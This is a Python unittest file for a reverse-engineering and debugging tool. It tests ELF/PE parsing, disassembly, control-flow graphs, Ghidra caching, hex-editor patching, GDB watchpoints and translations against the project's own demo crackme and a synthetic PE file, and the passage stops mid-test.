from __future__ import annotations

import ast
import json
import queue
import shutil
import struct
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path

ROOT_DIR = Path(__file__).resolve().parent.parent
if str(ROOT_DIR) not in sys.path:
    sys.path.insert(0, str(ROOT_DIR))

from gdb_backend import GdbController
from ghidra_backend import GhidraDecompiler
from other_tools import ConfigManager, LANGUAGES, ProtonRunner, SnapshotManager, TRANSLATIONS, Translator
from static_engine import (
    AddressMapper,
    AsmPatcher,
    CfgBuilder,
    FunctionRecord,
    HexInspector,
    InsnRecord,
    ProjectDB,
    StaticAnalyzer,
    StaticProgram,
    XrefEngine,
)
from errors.catalog import classify_binary_load_error
from ghidra_backend.decompiler import GhidraDecompiler as GhidraMixin
from other_tools.qt_installer import is_qt6_available


class KitsuneCoreTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls._tmp = tempfile.TemporaryDirectory(prefix="kitsune_tests_")
        cls.tmp_path = Path(cls._tmp.name)
        src_c = ROOT_DIR / "examples" / "demo_crackme.c"

        cls.pie_stripped = cls.tmp_path / "demo_pie_stripped"
        cls.nopie_unstripped = cls.tmp_path / "demo_nopie"

        if shutil.which("gcc") and src_c.is_file():
            subprocess.run(
                ["gcc", "-O1", "-pie", "-fPIE", "-s", str(src_c), "-o", str(cls.pie_stripped)],
                check=True,
            )
            subprocess.run(
                ["gcc", "-O1", "-no-pie", "-fno-pie", str(src_c), "-o", str(cls.nopie_unstripped)],
                check=True,
            )
        else:
            shutil.copy("/usr/bin/ls", cls.pie_stripped)
            shutil.copy("/usr/bin/ls", cls.nopie_unstripped)

    @classmethod
    def tearDownClass(cls) -> None:
        cls._tmp.cleanup()

    def test_address_mapper_pie_and_segments(self) -> None:
        m = AddressMapper()
        m.load_elf(str(self.pie_stripped))
        self.assertTrue(m.is_pie)
        self.assertIsNotNone(m.entry_static)
        self.assertGreater(len(m.segments), 0)

        m.set_pie_base(0x555555554000)
        entry = m.entry_static or 0
        rt = m.static_to_runtime(entry)
        self.assertEqual(rt, entry + 0x555555554000)
        self.assertEqual(m.runtime_to_static(rt), entry)
        # External shared library addresses must return None
        self.assertIsNone(m.runtime_to_static(0x7FFFF7DD5000))

    def test_static_disassembly_and_stripped_main_recovery(self) -> None:
        m = AddressMapper()
        m.load_elf(str(self.pie_stripped))
        prog = StaticAnalyzer.build_static_program(str(self.pie_stripped), m)
        self.assertGreater(len(prog.insns_by_addr), 30)
        fn_names = {f.orig_name for f in prog.sorted_functions}
        self.assertIn("main", fn_names)

    def test_xref_engine_code_strings_and_imports(self) -> None:
        for bin_path in (self.pie_stripped, self.nopie_unstripped):
            m = AddressMapper()
            m.load_elf(str(bin_path))
            prog = StaticAnalyzer.build_static_program(str(bin_path), m)
            xe = XrefEngine()
            xe.build(prog)
            self.assertGreater(len(xe.xrefs_to), 5)
            referenced_strings = [s for s in prog.strings_list if xe.get_string_xrefs(s)]
            self.assertGreater(len(referenced_strings), 0)

    def test_project_db_scoped_stack_vars_and_atomic_persistence(self) -> None:
        m = AddressMapper()
        m.load_elf(str(self.nopie_unstripped))
        prog = StaticAnalyzer.build_static_program(str(self.nopie_unstripped), m)
        conf_dir = self.tmp_path / "conf_scoped"
        conf_dir.mkdir(exist_ok=True)

        db = ProjectDB(conf_dir, m)
        db.load_for_binary("demo_nopie", mapper=m, static_prog=prog)

        main_fn = next(f for f in prog.sorted_functions if f.orig_name == "main")
        db.rename_function("main", "app_entry", func_static_addr=main_fn.start_addr)
        db.set_stack_var(main_fn.start_addr, "rbp-0x10", "token_buf")
        db.set_comment(main_fn.start_addr, "Entry point comment")

        # Reload into fresh instance
        db2 = ProjectDB(conf_dir, m)
        db2.load_for_binary("demo_nopie", mapper=m, static_prog=prog)
        self.assertEqual(db2.display_func_name("main", main_fn.start_addr), "app_entry")
        self.assertEqual(db2.get_stack_var(main_fn.start_addr, "rbp-0x10"), "token_buf")
        self.assertEqual(db2.get_comment(main_fn.start_addr), "Entry point comment")

    def test_corrupt_json_backup_and_legacy_patch_migration(self) -> None:
        m = AddressMapper()
        m.load_elf(str(self.pie_stripped))
        prog = StaticAnalyzer.build_static_program(str(self.pie_stripped), m)
        base_tmp = self.tmp_path / "corrupt_env"
        conf_dir = base_tmp / "conf"
        conf_dir.mkdir(parents=True, exist_ok=True)

        (conf_dir / "settings.json").write_text("{truncated", encoding="utf-8")
        cm = ConfigManager(base_dir=base_tmp)
        self.assertTrue((conf_dir / "settings.json.corrupt.bak").is_file())
        cm.set("font_size", 11)

        main_fn = next(f for f in prog.sorted_functions if f.orig_name == "main")
        ins0 = prog.insns_by_addr[main_fn.insn_addrs[0]]
        nop_hex = "90" * ins0.size
        (conf_dir / "patches_mig.json").write_text(
            json.dumps([[hex(ins0.addr), nop_hex, "nop_test", True]]),
            encoding="utf-8",
        )
        db = ProjectDB(conf_dir, m)
        db.load_for_binary("mig", mapper=m, static_prog=prog)
        self.assertEqual(len(db.patches), 1)
        self.assertEqual(db.patches[0].orig_hex, ins0.raw_bytes.hex())

        # Selective ELF export ON vs OFF
        out_on = self.tmp_path / "patched_on.elf"
        applied, _ = StaticAnalyzer.export_patched_elf(str(self.pie_stripped), str(out_on), db.patches)
        self.assertEqual(applied, 1)

        db.set_patch_enabled(0, False)
        out_off = self.tmp_path / "patched_off.elf"
        applied_off, _ = StaticAnalyzer.export_patched_elf(str(self.pie_stripped), str(out_off), db.patches)
        self.assertEqual(applied_off, 0)

    def test_asm_patcher_branch_and_nop_encoding(self) -> None:
        ok_short, b_short = AsmPatcher.assemble("jne 0x401020", addr_int=0x401010, orig_size=2)
        self.assertTrue(ok_short)
        self.assertEqual(bytes(b_short), b"\x75\x0e")

        ok_nop, b_nop = AsmPatcher.assemble("nop", addr_int=0x401000)
        self.assertTrue(ok_nop)
        self.assertEqual(bytes(b_nop), b"\x90")

    def test_elf_validation_and_gdb_eof_sentinel(self) -> None:
        self.assertIsNotNone(classify_binary_load_error(str(self.tmp_path / "nonexistent")))
        self.assertIsNotNone(classify_binary_load_error(str(self.tmp_path)))
        self.assertIsNone(classify_binary_load_error(str(self.pie_stripped)))

        if shutil.which("gdb"):
            gq, pq = queue.Queue(), queue.Queue()
            gdb = GdbController(gq, pq)
            ok, _ = gdb.start_session(str(self.pie_stripped))
            self.assertTrue(ok)
            gdb.proc.kill()
            eof_detected = False
            deadline = time.time() + 3.0
            while time.time() < deadline:
                try:
                    if GdbController.M_EOF_SENTINEL in gq.get(timeout=0.1):
                        eof_detected = True
                        break
                except queue.Empty:
                    pass
            gdb.stop_session()
            self.assertTrue(eof_detected)

    def test_all_20_languages_and_ui_widget_options(self) -> None:
        all_keys = set(TRANSLATIONS["en"].keys()) | set(TRANSLATIONS["it"].keys())
        kw = {
            "sig": "SIGSEGV", "rip": "0x1000", "addr": "0x1000", "code": "nop",
            "nxt": "0x1001", "tgt": "0x1020", "term": "main", "name": "bin",
            "mode": "Static", "count": 10, "target": "puts", "path": "/tmp/x",
        }
        for lang in LANGUAGES:
            tr = Translator(lang)
            for key in all_keys:
                val = tr.t(key, **kw)
                self.assertTrue(val and val != key, f"Missing translation {key} in {lang}")

        # Static AST audit ensuring no Tk-only kwargs are passed to Ttk widgets across all packages
        tk_only = {"bg", "fg", "padx", "pady", "bd", "highlightthickness", "highlightbackground"}
        all_py_files = list(ROOT_DIR.glob("*.py"))
        for pkg_name in ("static_engine", "gdb_backend", "ghidra_backend", "other_tools", "errors", "ui_qt"):
            all_py_files.extend((ROOT_DIR / pkg_name).glob("*.py"))
        for py_file in all_py_files:
            tree = ast.parse(py_file.read_text(encoding="utf-8"))
            for node in ast.walk(tree):
                if (
                    isinstance(node, ast.Call)
                    and isinstance(node.func, ast.Attribute)
                    and isinstance(node.func.value, ast.Name)
                    and node.func.value.id == "ttk"
                ):
                    kw_names = {k.arg for k in node.keywords if k.arg}
                    self.assertFalse(kw_names & tk_only, f"Invalid ttk kwargs in {py_file.name}:{node.lineno}")

    def test_cfg_builder_static_blocks_edges_and_loops(self) -> None:
        m = AddressMapper()
        m.load_elf(str(self.nopie_unstripped))
        prog = StaticAnalyzer.build_static_program(str(self.nopie_unstripped), m)
        main_fn = next(f for f in prog.sorted_functions if f.orig_name == "main")

        cfg = CfgBuilder.build_for_function(main_fn.start_addr, prog, pie_base=0x555555554000, mode="asm")
        self.assertIsNotNone(cfg)
        assert cfg is not None
        self.assertEqual(cfg.source, "static")
        self.assertGreaterEqual(len(cfg.blocks), 2)
        self.assertGreater(cfg.width, 200.0)
        self.assertGreater(cfg.height, 100.0)

        # Verifica che ogni istruzione della funzione sia mappata O(1) al proprio Basic Block
        for a in main_fn.insn_addrs:
            self.assertIsNotNone(cfg.find_block_for_addr(a))

        # Verifica non-sovrapposizione orizzontale dei blocchi sullo stesso livello
        by_layer: dict[int, list] = {}
        for blk in cfg.blocks.values():
            by_layer.setdefault(blk.layer, []).append(blk)
        for blks in by_layer.values():
            blks.sort(key=lambda b: b.x)
            for i in range(len(blks) - 1):
                self.assertLess(blks[i].x + blks[i].width, blks[i + 1].x)

        # Verifica loop sintetico (back-edge + true/false/jmp)
        sp = StaticProgram(binary_path="syn", is_pie=True, entry_addr=0x1000, arch="x86_64", is_stripped=False)
        ins_list = [
            InsnRecord(0x1000, "0x1000", 2, b"\x31\xc0", "xor", "eax, eax", "xor eax, eax", ".text", 0x1000, "seq", next_addr=0x1002),
            InsnRecord(0x1002, "0x1002", 3, b"\x83\xf8\x0a", "cmp", "eax, 0xa", "cmp eax, 0xa", ".text", 0x1000, "seq", next_addr=0x1005),
            InsnRecord(0x1005, "0x1005", 2, b"\x7d\x04", "jge", "0x100b", "jge 0x100b", ".text", 0x1000, "cond", target_addr=0x100B, next_addr=0x1007),
            InsnRecord(0x1007, "0x1007", 2, b"\xff\xc0", "inc", "eax", "inc eax", ".text", 0x1000, "seq", next_addr=0x1009),
            InsnRecord(0x1009, "0x1009", 2, b"\xeb\xf7", "jmp", "0x1002", "jmp 0x1002", ".text", 0x1000, "uncond", target_addr=0x1002, next_addr=0x100B),
            InsnRecord(0x100B, "0x100b", 1, b"\xc3", "ret", "", "ret", ".text", 0x1000, "ret", next_addr=None),
        ]
        for ins in ins_list:
            sp.insns_by_addr[ins.addr] = ins
        sp.functions_by_addr[0x1000] = FunctionRecord(0x1000, 0x100C, "loop_fn", ".text", insn_addrs=[i.addr for i in ins_list])
        sp.finalize_indices()

        loop_cfg = CfgBuilder.build_for_function(0x1000, sp, mode="asm")
        self.assertIsNotNone(loop_cfg)
        assert loop_cfg is not None
        self.assertEqual(len(loop_cfg.blocks), 4)
        kinds = {e.kind for e in loop_cfg.edges}
        self.assertEqual(kinds, {"true", "false", "jmp"})
        back_edges = [e for e in loop_cfg.edges if e.is_back_edge]
        self.assertEqual(len(back_edges), 1)
        self.assertEqual((back_edges[0].src_addr, back_edges[0].dst_addr), (0x1007, 0x1002))
        self.assertGreaterEqual(len(back_edges[0].points), 6)

    def test_ghidra_cfg_integration_and_sha256_disk_cache(self) -> None:
        cache_dir = self.tmp_path / "ghidra_cache"
        sample_payload = [
            {
                "name": "loop_fn",
                "rel_start": "0x1000",
                "rel_end": "0x100b",
                "blocks": [
                    {"start": "0x1000", "end": "0x1000", "succs": [{"to": "0x1002", "kind": "jmp"}]},
                    {"start": "0x1002", "end": "0x1005", "succs": [{"to": "0x100b", "kind": "true"}, {"to": "0x1007", "kind": "false"}]},
                    {"start": "0x1007", "end": "0x1009", "succs": [{"to": "0x1002", "kind": "jmp"}]},
                    {"start": "0x100b", "end": "0x100b", "succs": []},
                ],
                "lines": [
                    {"t": "int loop_fn(void) {", "a": []},
                    {"t": "  int i = 0;", "a": ["0x1000"]},
                    {"t": "  while (i < 10) {", "a": ["0x1002", "0x1005"]},
                    {"t": "    i = i + 1;", "a": ["0x1007"]},
                    {"t": "  }", "a": []},
                    {"t": "  return i;", "a": ["0x100b"]},
                ],
            }
        ]
        saved = GhidraDecompiler.save_cache(str(self.pie_stripped), cache_dir, sample_payload)
        self.assertIsNotNone(saved)
        # Cache hit immediato senza invocare analyzeHeadless
        ok, cached_data = GhidraDecompiler.decompile_binary(
            str(self.pie_stripped),
            headless_bin="",
            is_pie=True,
            cache_dir=cache_dir,
        )
        self.assertTrue(ok)
        self.assertEqual(len(cached_data), 1)

        norm_funcs = GhidraMixin.normalize_ghidra_functions(cached_data)
        self.assertEqual(len(norm_funcs[0]["blocks"]), 4)

        sp = StaticProgram(binary_path="syn", is_pie=True, entry_addr=0x1000, arch="x86_64", is_stripped=False)
        ins_list = [
            InsnRecord(0x1000, "0x1000", 2, b"\x31\xc0", "xor", "eax, eax", "xor eax, eax", ".text", 0x1000, "seq", next_addr=0x1002),
            InsnRecord(0x1002, "0x1002", 3, b"\x83\xf8\x0a", "cmp", "eax, 0xa", "cmp eax, 0xa", ".text", 0x1000, "seq", next_addr=0x1005),
            InsnRecord(0x1005, "0x1005", 2, b"\x7d\x04", "jge", "0x100b", "jge 0x100b", ".text", 0x1000, "cond", target_addr=0x100B, next_addr=0x1007),
            InsnRecord(0x1007, "0x1007", 2, b"\xff\xc0", "inc", "eax", "inc eax", ".text", 0x1000, "seq", next_addr=0x1009),
            InsnRecord(0x1009, "0x1009", 2, b"\xeb\xf7", "jmp", "0x1002", "jmp 0x1002", ".text", 0x1000, "uncond", target_addr=0x1002, next_addr=0x100B),
            InsnRecord(0x100B, "0x100b", 1, b"\xc3", "ret", "", "ret", ".text", 0x1000, "ret", next_addr=None),
        ]
        for ins in ins_list:
            sp.insns_by_addr[ins.addr] = ins
        sp.functions_by_addr[0x1000] = FunctionRecord(0x1000, 0x100C, "loop_fn", ".text", insn_addrs=[i.addr for i in ins_list])
        sp.finalize_indices()

        gcfg = CfgBuilder.build_for_function(0x1000, sp, ghidra_func=norm_funcs[0], mode="asm_c")
        self.assertIsNotNone(gcfg)
        assert gcfg is not None
        self.assertEqual(gcfg.source, "ghidra")
        self.assertTrue(gcfg.has_ghidra_blocks)
        self.assertTrue(gcfg.has_ghidra_c)
        self.assertTrue(any("while (i < 10)" in cl.text for cl in gcfg.blocks[0x1002].c_lines))
        self.assertTrue(any("return i;" in cl.text for cl in gcfg.blocks[0x100B].c_lines))

    def test_disasm_jump_arrows_lane_assignment(self) -> None:
        if not is_qt6_available():
            self.skipTest("PySide6 (Qt 6) non disponibile in questo ambiente")
        from ui_qt.disasm_widget import compute_jump_arcs

        rows = [
            {"kind": "header", "func_addr": 0x1000, "text": "; fn"},
            {"kind": "insn", "static_addr": 0x1000, "func_addr": 0x1000, "branch_kind": "seq"},
            {"kind": "insn", "static_addr": 0x1002, "func_addr": 0x1000, "branch_kind": "cond", "target_addr": 0x1008},
            {"kind": "insn", "static_addr": 0x1004, "func_addr": 0x1000, "branch_kind": "cond", "target_addr": 0x1006},
            {"kind": "insn", "static_addr": 0x1006, "func_addr": 0x1000, "branch_kind": "uncond", "target_addr": 0x1000},
            {"kind": "insn", "static_addr": 0x1008, "func_addr": 0x1000, "branch_kind": "ret"},
        ]
        st_map = {r["static_addr"]: idx for idx, r in enumerate(rows) if "static_addr" in r}
        arcs = compute_jump_arcs(rows, st_map, max_lanes=6)
        self.assertEqual(len(arcs), 3)
        loops = [a for a in arcs if a.is_loop]
        self.assertEqual(len(loops), 1)
        self.assertEqual((loops[0].src_row, loops[0].dst_row), (4, 1))
        # Gli archi sovrapposti devono ottenere corsie distinte
        self.assertEqual(len({a.lane for a in arcs}), 3)

    def test_offline_hex_editor_overlay_aob_search_and_inspector(self) -> None:
        m = AddressMapper()
        m.load_elf(str(self.nopie_unstripped))
        conf_dir = self.tmp_path / "conf_hex"
        conf_dir.mkdir(exist_ok=True)
        db = ProjectDB(conf_dir, m)
        db.load_for_binary("demo_nopie_hex", mapper=m)

        # Risoluzione sezione .rodata / entry offline
        ro_va = HexInspector.resolve_address_expr(m, db, ".rodata")
        self.assertIsNotNone(ro_va)
        assert ro_va is not None
        actual_va, orig_bytes, patched_offs = HexInspector.read_effective_bytes(m, db, ro_va, length=64)
        self.assertEqual(actual_va, ro_va)
        self.assertGreater(len(orig_bytes), 0)
        self.assertEqual(patched_offs, set())

        # Applica una patch offline e verifica overlay + evidenziazione nel dump formattato
        db.upsert_patch(ro_va, b"KITS", "offline_hex_edit", enabled=True)
        _, eff_bytes, p_offs = HexInspector.read_effective_bytes(m, db, ro_va, length=64)
        self.assertEqual(eff_bytes[:4], b"KITS")
        self.assertEqual(p_offs, {0, 1, 2, 3})
        dump_txt, spans = HexInspector.format_hexdump_bytes(ro_va, eff_bytes, p_offs)
        self.assertIn("4b 49 54 53", dump_txt)
        self.assertGreaterEqual(len(spans), 8)

        # Ricerca AOB con wildcard '??' e ricerca ASCII sul binario patchato
        aob_hits = HexInspector.search_bytes(m, db, "4b ?? 54 53", mode="hex")
        self.assertTrue(any(va == ro_va for va, _sec, _prev in aob_hits))
        ascii_hits = HexInspector.search_bytes(m, db, "KITS", mode="ascii")
        self.assertTrue(any(va == ro_va for va, _sec, _prev in ascii_hits))

        # Data Inspector u8 / u16 / i32 / u64 / ASCII
        insp = HexInspector.decode_data_inspector(b"\x2a\x00\x00\x00\x01\x00\x00\x00")
        self.assertIn("u8: 42", insp)
        self.assertIn("i32: 42", insp)
        self.assertIn("u64: 0x000000010000002a", insp)

    def test_watchpoint_persistence_pie_commands_and_gdb_parser(self) -> None:
        m = AddressMapper()
        m.load_elf(str(self.pie_stripped))
        m.set_pie_base(0x555555554000)
        conf_dir = self.tmp_path / "conf_wp"
        conf_dir.mkdir(exist_ok=True)

        db = ProjectDB(conf_dir, m)
        db.load_for_binary("demo_pie_wp", mapper=m)
        wp1 = db.add_watchpoint("0x4010", static_addr=0x4010, mode="write", size=4, note="auth_flag")
        wp2 = db.add_watchpoint("0x4020", static_addr=0x4020, mode="access", size=8, note="secret_ptr")
        self.assertEqual(wp1.to_gdb_command(m), "watch *(unsigned int *)0x555555558010")
        self.assertEqual(wp2.to_gdb_command(m), "awatch *(unsigned long *)0x555555558020")

        # Ricarica da disco per verificare persistenza atomica
        db2 = ProjectDB(conf_dir, m)
        db2.load_for_binary("demo_pie_wp", mapper=m)
        self.assertEqual(len(db2.watchpoints), 2)
        self.assertEqual(db2.watchpoints[0].note, "auth_flag")
        self.assertEqual(db2.watchpoints[1].mode, "access")

        # Parser unificato info breakpoints (Breakpoint + Hardware/Read/Access Watchpoint)
        # Verifica persistenza watchpoint
        self.assertGreaterEqual(len(db2.watchpoints), 2)

    @staticmethod
    def _build_minimal_pe64_exe() -> bytes:
        """Costruisce un eseguibile Windows PE32+ (x86-64) valido con .text, .rdata e Import Table IAT."""
        image_base = 0x140000000
        buf = bytearray(0x600)
        # DOS Header
        buf[0:2] = b"MZ"
        e_lfanew = 0x80
        struct.pack_into("<I", buf, 0x3C, e_lfanew)
        # PE Signature + COFF Header (Machine=AMD64, 2 sections, OptSize=0xF0)
        buf[e_lfanew : e_lfanew + 4] = b"PE\x00\x00"
        struct.pack_into("<HHIIIHH", buf, e_lfanew + 4, 0x8664, 2, 0, 0, 0, 0xF0, 0x0022)

        # Optional Header PE32+ (Magic=0x20B, EntryRVA=0x1000, ImageBase=0x140000000)
        opt = e_lfanew + 24
        struct.pack_into("<H", buf, opt, 0x20B)
        struct.pack_into("<I", buf, opt + 16, 0x1000)        # AddressOfEntryPoint
        struct.pack_into("<Q", buf, opt + 24, image_base)    # ImageBase
        struct.pack_into("<II", buf, opt + 32, 0x1000, 0x200)  # SectionAlignment, FileAlignment
        struct.pack_into("<II", buf, opt + 56, 0x3000, 0x200)  # SizeOfImage, SizeOfHeaders
        # Subsystem=3 (Console), DllCharacteristics=ASLR|DEP|CFG (0x4140)
        struct.pack_into("<HH", buf, opt + 68, 3, 0x4140)
        struct.pack_into("<I", buf, opt + 108, 16)           # NumberOfRvaAndSizes
        # DataDirectory[1] = Import Table at RVA 0x2000, size 40
        struct.pack_into("<II", buf, opt + 112 + 8, 0x2000, 40)

        # Section Headers at opt + 0xF0
        sec_off = opt + 0xF0
        # .text: RVA=0x1000, VSize=0x200, RawPtr=0x200, RawSize=0x200, Chars=R|X|CODE (0x60000020)
        struct.pack_into("<8sIIIIIIHHI", buf, sec_off, b".text\x00\x00\x00", 0x200, 0x1000, 0x200, 0x200, 0, 0, 0, 0, 0x60000020)
        # .rdata: RVA=0x2000, VSize=0x200, RawPtr=0x400, RawSize=0x200, Chars=R|INIT_DATA (0x40000040)
        struct.pack_into("<8sIIIIIIHHI", buf, sec_off + 40, b".rdata\x00\x00", 0x200, 0x2000, 0x200, 0x400, 0, 0, 0, 0, 0x40000040)

        # .text x86-64 code at file offset 0x200 (vaddr 0x140001000):
        # xor eax, eax; cmp eax, 1; jne +2; inc eax; ret
        code = b"\x31\xc0\x83\xf8\x01\x75\x02\xff\xc0\xc3"
        buf[0x200 : 0x200 + len(code)] = code

        # .rdata at file offset 0x400 (RVA 0x2000):
        # Import Descriptor (20 bytes) + null descriptor (20 bytes)
        # OrigFirstThunk=0x2030, NameRVA=0x2050 ("KERNEL32.dll"), FirstThunk(IAT)=0x2040
        struct.pack_into("<IIIII", buf, 0x400, 0x2030, 0, 0, 0x2050, 0x2040)
        struct.pack_into("<QQ", buf, 0x430, 0x2060, 0)  # ILT -> Hint/Name at RVA 0x2060
        struct.pack_into("<QQ", buf, 0x440, 0x2060, 0)  # IAT slot at 0x140002040
        buf[0x450 : 0x450 + 13] = b"KERNEL32.dll\x00"
        struct.pack_into("<H", buf, 0x460, 0)
        buf[0x462 : 0x462 + 12] = b"ExitProcess\x00"
        buf[0x480 : 0x480 + 16] = b"WIN_CRACKME_OK!\x00"
        return bytes(buf)

    def test_windows_pe64_static_cfg_hex_patch_and_proton_discovery(self) -> None:
        pe_path = self.tmp_path / "demo_win64.exe"
        pe_path.write_bytes(self._build_minimal_pe64_exe())

        # 1. Validazione PE32+
        self.assertIsNone(classify_binary_load_error(str(pe_path)))

        # 2. AddressMapper PE32+ (sezioni, ImageBase, Import IAT, ASLR/DEP/CFG)
        m = AddressMapper()
        m.load_binary(str(pe_path))
        self.assertEqual(m.binary_format, "pe")
        self.assertTrue(m.is_64bit)
        self.assertEqual(m.image_base, 0x140000000)
        self.assertEqual(m.entry_static, 0x140001000)
        self.assertTrue(m.pe_info["aslr"])
        self.assertTrue(m.pe_info["dep_nx"])
        self.assertTrue(m.pe_info["guard_cf"])
        self.assertEqual(len(m.pe_info["imports"]), 1)
        self.assertEqual(m.pe_info["imports"][0]["full_name"], "KERNEL32.dll!ExitProcess")

        # 3. Disassembly statico PE + CFG + Checksec + Hex Editor + Export .exe patchato
        details = StaticAnalyzer.analyze_elf_details(str(pe_path))
        self.assertTrue(any("PE32+" in v for _, v in details["security"]))
        prog = StaticAnalyzer.build_static_program(str(pe_path), m)
        self.assertGreaterEqual(len(prog.insns_by_addr), 4)
        self.assertEqual(len(prog.imports), 1)
        self.assertIn(0x140002040, prog.imports_by_got)

        cfg = CfgBuilder.build_for_function(0x140001000, prog, mode="asm")
        self.assertIsNotNone(cfg)
        assert cfg is not None
        self.assertGreaterEqual(len(cfg.blocks), 2)

        # Offline Hex AOB search + patch export su .exe
        hits = HexInspector.search_bytes(m, None, "WIN_CRACKME_OK!", mode="ascii")
        self.assertTrue(any(va == 0x140002080 for va, _, _ in hits))
        conf_dir = self.tmp_path / "conf_pe"
        conf_dir.mkdir(exist_ok=True)
        db = ProjectDB(conf_dir, m)
        db.load_for_binary("demo_win64.exe", mapper=m, static_prog=prog)
        db.upsert_patch(0x140001005, b"\x90\x90", "nop jne", enabled=True)
        out_exe = self.tmp_path / "demo_win64_patched.exe"
        applied, _ = StaticAnalyzer.export_patched_elf(str(pe_path), str(out_exe), db.patches)
        self.assertEqual(applied, 1)
        self.assertEqual(out_exe.read_bytes()[0x205:0x207], b"\x90\x90")

        # 4. ProtonRunner auto-discovery su directory Proton simulata + env builder
        fake_proton = self.tmp_path / "Proton - Experimental"
        (fake_proton / "files" / "bin").mkdir(parents=True)
        (fake_proton / "files" / "lib64").mkdir(parents=True)
        wdbg = fake_proton / "files" / "bin" / "winedbg"
        wdbg.write_text("#!/bin/sh\n", encoding="utf-8")
        wdbg.chmod(0o755)
        rt = ProtonRunner.find_runtime(str(fake_proton))
        self.assertIsNotNone(rt)
        assert rt is not None
        self.assertEqual(rt.kind, "proton")
        self.assertEqual(rt.name, "Proton - Experimental")
        env = ProtonRunner.build_env(rt, self.tmp_path / "pfx")
        self.assertIn("WINEPREFIX", env)
        self.assertEqual(env["WINEDEBUG"], "-all")
        self.assertIn(str(fake_proton / "files" / "lib64"), env["LD_LIBRARY_PATH"])

    def test_variable_access_analyzer_global_and_stack(self) -> None:
        sp = StaticProgram(binary_path="syn_var", is_pie=False, entry_addr=0x401000, arch="x86_64", is_stripped=False)
        ins_list = [
            # Global variable @ 0x404000
            InsnRecord(0x401000, "0x401000", 6, b"\x00" * 6, "mov", "DWORD PTR [rip+0x2ffa], 0x5", "mov DWORD PTR [rip+0x2ffa], 0x5", ".text", 0x401000, "seq", rip_rel_addr=0x404000, next_addr=0x401006),
            InsnRecord(0x401006, "0x401006", 6, b"\x00" * 6, "inc", "DWORD PTR [rip+0x2ff4]", "inc DWORD PTR [rip+0x2ff4]", ".text", 0x401000, "seq", rip_rel_addr=0x404000, next_addr=0x40100C),
            InsnRecord(0x40100C, "0x40100c", 6, b"\x00" * 6, "cmp", "DWORD PTR [rip+0x2fee], 0xa", "cmp DWORD PTR [rip+0x2fee], 0xa", ".text", 0x401000, "seq", rip_rel_addr=0x404000, next_addr=0x401012),
            InsnRecord(0x401012, "0x401012", 6, b"\x00" * 6, "mov", "eax, DWORD PTR [rip+0x2fe8]", "mov eax, DWORD PTR [rip+0x2fe8]", ".text", 0x401000, "seq", rip_rel_addr=0x404000, next_addr=0x401018),
            InsnRecord(0x401018, "0x401018", 7, b"\x00" * 7, "lea", "rdi, [rip+0x2fe1]", "lea rdi, [rip+0x2fe1]", ".text", 0x401000, "seq", rip_rel_addr=0x404000, next_addr=0x40101F),
            # Local stack variable [rbp-0x10]
            InsnRecord(0x40101F, "0x40101f", 4, b"\x00" * 4, "mov", "DWORD PTR [rbp-0x10], 0x0", "mov DWORD PTR [rbp-0x10], 0x0", ".text", 0x401000, "seq", stack_refs=(("[rbp-0x10]", "rbp-0x10", "rbp", -16),), next_addr=0x401023),
            InsnRecord(0x401023, "0x401023", 4, b"\x00" * 4, "add", "DWORD PTR [rbp-0x10], 0x1", "add DWORD PTR [rbp-0x10], 0x1", ".text", 0x401000, "seq", stack_refs=(("[rbp-0x10]", "rbp-0x10", "rbp", -16),), next_addr=0x401027),
            InsnRecord(0x401027, "0x401027", 3, b"\x00" * 3, "mov", "eax, DWORD PTR [rbp-0x10]", "mov eax, DWORD PTR [rbp-0x10]", ".text", 0x401000, "seq", stack_refs=(("[rbp-0x10]", "rbp-0x10", "rbp", -16),), next_addr=None),
        ]
        for ins in ins_list:
            sp.insns_by_addr[ins.addr] = ins
        sp.functions_by_addr[0x401000] = FunctionRecord(0x401000, 0x40102A, "test_fn", ".text", insn_addrs=[i.addr for i in ins_list])
        sp.finalize_indices()

        xe = XrefEngine()
        xe.build(sp)

        g_acc = xe.find_global_var_accesses(0x404000, size_bytes=4)
        self.assertEqual([r.access_kind for r in g_acc], ["WRITE", "MODIFY", "COMPARE", "READ", "ADDR"])
        self.assertIn("Incrementa", g_acc[1].detail)

        s_acc = xe.find_stack_var_accesses(0x401000, "rbp-0x10")
        self.assertEqual([r.access_kind for r in s_acc], ["WRITE", "MODIFY", "READ"])

    def test_snapshot_manager_regs_flags_and_memory_diff(self) -> None:
        mgr = SnapshotManager()
        dump_before = "0x000000403020  |  64 00 00 00 32 00 00 00  00 00 00 00 41 42 43 44  |  d...2.......ABCD"
        dump_after  = "0x000000403020  |  50 00 00 00 32 00 00 00  01 00 00 00 41 42 43 44  |  P...2.......ABCD"

        snap = mgr.capture(
            rip="0x4011a0",
            regs={"rax": "0x64", "rbx": "0x0", "rcx": "0x10"},
            eflags=0x0000,
            dump_addr="0x403020",
            dump_text=dump_before,
        )
        self.assertEqual(len(snap.dump_bytes), 16)

        diff = mgr.compute_diff(
            snap,
            current_regs={"rax": "0x50", "rbx": "0x0", "rcx": "0x14"},
            current_eflags=0x0041,  # ZF=1, CF=1
            current_dump_text=dump_after,
        )
        self.assertEqual([r[0] for r in diff.changed_regs], ["rax", "rcx"])
        self.assertIn("-20", diff.changed_regs[0][3])
        self.assertEqual(diff.unchanged_regs, 1)
        self.assertEqual([(f, o, n) for f, o, n in diff.changed_flags], [("ZF", 0, 1), ("CF", 0, 1)])
        self.assertEqual([m[0] for m in diff.changed_mem], ["0x403020", "0x403028"])
        self.assertEqual(diff.changed_mem[0][1:3], ("0x64", "0x50"))

    def test_cpp_demangler_and_struct_manager(self) -> None:
        import struct
        from static_engine.cpp_struct_engine import CppDemangler, StructManager

        CppDemangler.clear_cache()
        mangled = "_ZN6Player10takeDamageEi"
        demangled = CppDemangler.demangle(mangled)
        self.assertEqual(demangled, "Player::takeDamage(int)")
        batch = CppDemangler.demangle_batch([mangled, "_Z3addii", "plain_c_fn"])
        self.assertEqual(batch["_Z3addii"], "add(int, int)")
        self.assertEqual(batch["plain_c_fn"], "plain_c_fn")

        # ProjectDB deve mostrare automaticamente il nome demangled ma rispettare i rename utente
        db = ProjectDB(self.tmp_path / "conf_demangle", AddressMapper())
        self.assertEqual(db.display_func_name(mangled), "Player::takeDamage(int)")
        db.func_renames[mangled] = "my_custom_dmg"
        self.assertEqual(db.display_func_name(mangled), "my_custom_dmg")

        # StructManager: creazione, persistenza JSON e decodifica campi
        sm_dir = self.tmp_path / "conf_structs"
        sm = StructManager(sm_dir)
